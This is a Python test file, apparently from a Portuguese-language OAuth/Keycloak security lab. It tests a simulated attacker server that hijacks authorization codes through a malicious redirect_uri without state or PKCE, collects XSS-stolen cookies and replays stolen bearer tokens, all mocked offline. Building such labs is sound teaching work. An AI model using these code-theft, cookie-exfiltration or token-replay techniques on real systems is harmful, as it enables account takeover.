"""Testes offline do servidor do atacante (Keycloak e API simulados).
Execução (dentro de attacker/):  python -m unittest discover -s tests -v
"""
import html
import os
import sys
import unittest
from unittest.mock import patch
from urllib.parse import parse_qs, urlparse

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))
import app as attacker  # noqa: E402


class Resp:
    def __init__(self, status, body="", text=""):
        self.status_code, self._b, self.text = status, body, text or str(body)

    def json(self):
        return self._b


def qs(url):
    return {k: v[0] for k, v in parse_qs(urlparse(url).query).items()}


class RedirectUriAttack(unittest.TestCase):
    def setUp(self):
        attacker.LOOT.clear()
        self.c = attacker.app.test_client()

    def test_link_malicioso_usa_redirect_uri_proprio_e_sem_protecoes(self):
        r = self.c.get("/redirect-uri")
        raw = html.unescape(r.data.decode().split('<pre>')[1].split('</pre>')[0])
        q = qs(raw)
        self.assertEqual(q["client_id"], "webapp-vulnerable")
        self.assertEqual(q["redirect_uri"], "http://localhost:6666/steal/code")
        self.assertNotIn("state", q)
        self.assertNotIn("code_challenge", q)

    def test_steal_code_sem_code(self):
        r = self.c.get("/steal/code")
        self.assertIn(b"Nenhum", r.data)

    def test_steal_code_erro_do_keycloak(self):
        r = self.c.get("/steal/code?error=access_denied")
        self.assertIn(b"access_denied", r.data)

    def test_steal_code_troca_sucesso(self):
        with patch.object(attacker.requests, "post") as post:
            post.return_value = Resp(200, {"access_token": "AT.123", "scope": "openid api:read api:write api:admin"})
            r = self.c.get("/steal/code?code=abc123")
        sent = post.call_args.kwargs["data"]
        self.assertEqual(sent["client_id"], "webapp-vulnerable")
        self.assertEqual(sent["redirect_uri"], "http://localhost:6666/steal/code")
        self.assertNotIn("code_verifier", sent)   # [ATAQUE] nenhum PKCE enviado
        self.assertIn(b"AT.123", r.data)
        self.assertEqual(attacker.LOOT[0]["kind"], "redirect_uri")
        self.assertEqual(attacker.LOOT[0]["access_token"], "AT.123")

    def test_steal_code_troca_recusada(self):
        with patch.object(attacker.requests, "post") as post:
            post.return_value = Resp(400, text="invalid_grant")
            r = self.c.get("/steal/code?code=abc123")
        self.assertIn(b"Falhou", r.data)
        self.assertEqual(attacker.LOOT[0]["status"], "troca recusada")


class CollectXss(unittest.TestCase):
    def setUp(self):
        attacker.LOOT.clear()
        self.c = attacker.app.test_client()

    def test_collect_registra_payload(self):
        r = self.c.get("/collect?data=cookie=abc")
        self.assertEqual(r.status_code, 204)
        self.assertEqual(attacker.LOOT[0]["kind"], "xss")
        self.assertIn("cookie=abc", attacker.LOOT[0]["payload"])


class ReplayToken(unittest.TestCase):
    def setUp(self):
        attacker.LOOT.clear()
        self.c = attacker.app.test_client()

    def test_replay_sem_token(self):
        r = self.c.get("/replay")
        self.assertIn(b"Informe um token", r.data)

    def test_replay_chama_todos_os_endpoints_com_bearer(self):
        with patch.object(attacker.requests, "request") as req:
            req.return_value = Resp(200, {"ok": True}, text='{"ok": true}')
            r = self.c.get("/replay?token=AT.roubado")
        self.assertEqual(req.call_count, 4)
        for call in req.call_args_list:
            self.assertEqual(call.kwargs["headers"]["Authorization"], "Bearer AT.roubado")
        self.assertEqual(attacker.LOOT[0]["kind"], "replay")


class Painel(unittest.TestCase):
    def test_index_e_limpar(self):
        c = attacker.app.test_client()
        attacker.log_loot("teste", status="x")
        self.assertIn(b"teste", c.get("/").data)
        c.post("/loot/clear")
        self.assertEqual(attacker.LOOT, [])


if __name__ == "__main__":
    unittest.main()